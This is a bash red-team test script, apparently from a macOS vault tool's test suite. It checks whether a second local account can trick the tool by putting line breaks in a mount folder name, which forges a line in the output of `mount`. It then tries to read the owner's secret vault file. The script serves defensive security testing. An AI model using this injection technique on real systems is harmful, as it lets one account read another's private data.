#!/bin/bash
# Vault refuses a mount folder on a disk that ignores who owns a folder, and learns that from the text of `mount`. The
# other account mounts an image of its own at a folder with line breaks in its name, so that a line of its choice is in
# that text: "x on <the owner's folder> (apfs, local)". Does Vault then mount there, and can the other account read it?
source "$(dirname "$0")/lib.sh"
make_control_image
chmod 700 "$HOME"
# The disk of the owner, like an external one: macOS ignores owners there.
hdiutil create -size 32m -fs HFS+ -volname OUTSIDE "$HOME/outside.dmg" >/dev/null 2>&1 || not_run "no outside disk"
outside=$(hdiutil attach -nobrowse -owners off "$HOME/outside.dmg" 2>/dev/null)
CONTROL_DISK=$(awk 'NR == 1 { print $1 }' <<<"$outside")
CONTROL_AT=$(awk -F'\t' '/\/Volumes\// { print $NF }' <<<"$outside")
[[ -n "$CONTROL_AT" ]] || not_run "the outside disk is not mounted"
cp "$HOME/control.dmg" /Users/Shared/vvault-attack/in/control.$$.dmg
trap 'status=$?; vv off test --json >/dev/null 2>&1; rm -f /Users/Shared/vvault-attack/in/control.$$.dmg; (exit $status); cleanup' EXIT
closed="$CONTROL_AT/closed"
mkdir -m 700 "$closed" || not_run "no folder on the control disk"
create() { printf 'redteam-pw\n' | vv create test --size 32M --quick --mount "$closed/vault" --password-stdin --json 2>&1; }
said=$(create) && not_run "it takes a folder on a disk without owners even without the attack"
echo "without the attack: $said"
grep -q 'ignores who owns' <<<"$said" || not_run "refused for another reason"
arch -arm64 bash "$ROOT/scripts/mac/attack-job.sh" 120 "own=\$(cd \$(mktemp -d /tmp/rt-other.XXXXXX) && pwd -P); cp /Users/Shared/vvault-attack/in/control.$$.dmg \$own/i.dmg
at=\"\$own/a
x on $closed (apfs, local)
b\"; mkdir -p \"\$at\"; hdiutil attach -nobrowse -mountpoint \"\$at\" \$own/i.dmg
for i in \$(seq 1 160); do ls '$closed/vault' 2>/dev/null | grep -q secret-name && { cat '$closed'/vault/secret-name.txt; break; }; sleep 0.25; done
ls -ldn /Volumes/*/closed '$closed'/vault; ls '$closed/vault'; cat '$closed'/vault/secret-name.txt; /sbin/mount | grep -F '$closed/vault'
hdiutil detach -force \"\$at\"; rm -rf \$own; echo done" >"$HOME/other" 2>&1 &
job=$!
for ((i = 0; i < 80; i++)); do /sbin/mount | grep -qxF "x on $closed (apfs, local)" && break; sleep 0.25; done
/sbin/mount | grep -qxF "x on $closed (apfs, local)" && forged=yes || forged=no
echo "a line of the other account in the text of mount: $forged"
/sbin/mount | grep -A3 'rt-other' | cat -v
said=$(create)
created=$?
echo "with the attack: $said"
if [[ $created == 0 ]]; then
    try_on test && echo SECRET-IN-VAULT >"$closed/vault/secret-name.txt"
    /sbin/mount | grep -F " on $closed/"
fi
wait $job
cat "$HOME/other"
grep -q '^done' "$HOME/other" || not_run "the other account's job did not end"
grep -q SECRET-IN-VAULT "$HOME/other" && through "the other account read a file of the vault that is on"
[[ $created == 0 ]] && through "a mount folder on a disk without owners was taken"
[[ $forged == yes ]] || held "mount does not print line breaks as they are"
held "refused in spite of the line"
